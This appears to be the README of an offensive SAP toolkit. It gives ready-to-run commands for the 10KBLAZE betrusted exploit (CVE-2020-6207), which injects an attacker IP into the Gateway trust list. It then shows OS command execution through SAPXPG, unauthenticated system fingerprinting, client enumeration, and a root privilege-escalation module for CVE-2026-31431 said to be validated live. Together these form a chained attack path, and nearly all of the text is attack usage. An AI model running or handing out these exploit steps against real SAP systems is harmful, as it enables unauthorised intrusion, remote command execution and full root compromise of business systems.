# Standalone Tools

Each standalone tool works independently with no external dependencies (Python 3 stdlib only).  After the modules reorg they live under `modules/<group>/`, but you can run them by path or import them as a module.

## sap_ms_betrusted.py — 10KBLAZE betrusted (`modules/exploitation/`)

Register a fake application server with the SAP Message Server to inject the attacker's IP into the Gateway's trusted host list:

```bash
# Check if MS internal port is unprotected (CVE-2020-6207)
python3 modules/exploitation/sap_ms_betrusted.py check-acl -t 192.168.1.100 -n 0

# Run the betrusted attack (inject attacker IP as trusted)
python3 modules/exploitation/sap_ms_betrusted.py exploit \
    -t 192.168.1.100 -p 3901 -n 0 \
    -a 192.168.2.210 \
    --dp-version 14 -v

# For older kernels (742): use dp-version 11
python3 modules/exploitation/sap_ms_betrusted.py exploit \
    -t 192.168.1.100 -p 3941 -n 40 \
    -a 192.168.2.210 \
    --dp-version 11 --old-kernel -v
```

After betrusted injects trust, use `sap_gw_xpg_standalone.py` to execute commands via the gateway. The betrusted connection must stay open while running SAPXPG (trust is revoked on disconnect).

## sap_gw_xpg_standalone.py — Gateway SAPXPG (`modules/exploitation/`)

Gateway SAPXPG command execution:

```bash
python3 modules/exploitation/sap_gw_xpg_standalone.py \
    --host 192.168.1.100 --port 3300 \
    --sid S4H --hostname s4hanadev \
    --command whoami --params "" \
    --kernel 793 -v
```

## sap_rfc_system_info.py — Unauthenticated system info (`modules/protocols/`)

Unauthenticated system info retrieval (supports SAProuter):

```bash
python3 modules/protocols/sap_rfc_system_info.py -t 192.168.1.100 -p 3300 -v
python3 modules/protocols/sap_rfc_system_info.py -t 172.31.14.107 -p 3200 -R 198.51.100.53:3299 -v
```

Extracts SID, hostname, OS, kernel version, database type, and IP addresses using four probe methods (V6 single-packet, V2 error leak, Chipik-style, DIAG login screen).

## sap_client_enum.py — DIAG client enumeration (`modules/discovery/`)

```bash
python3 modules/discovery/sap_client_enum.py -t 192.168.1.100 -p 3200
```

Discovers valid client numbers (000–999) by testing DIAG logon responses.

## sapmap_copyfail.py — CVE-2026-31431 root LPE (`modules/exploitation/`)

Programmatic check + one-shot root command execution against an authenticated SAP node (uses SAPXPG to drop the patcher and read its output back).  Validated live on SUSE Linux 6.4.0; safe pre-flight verifies the kernel range AND a working AF_ALG `authencesn` bind before doing anything destructive.  Imported from the GUI via the right-click LPE menu — the standalone module is also importable for scripted scenarios.

---
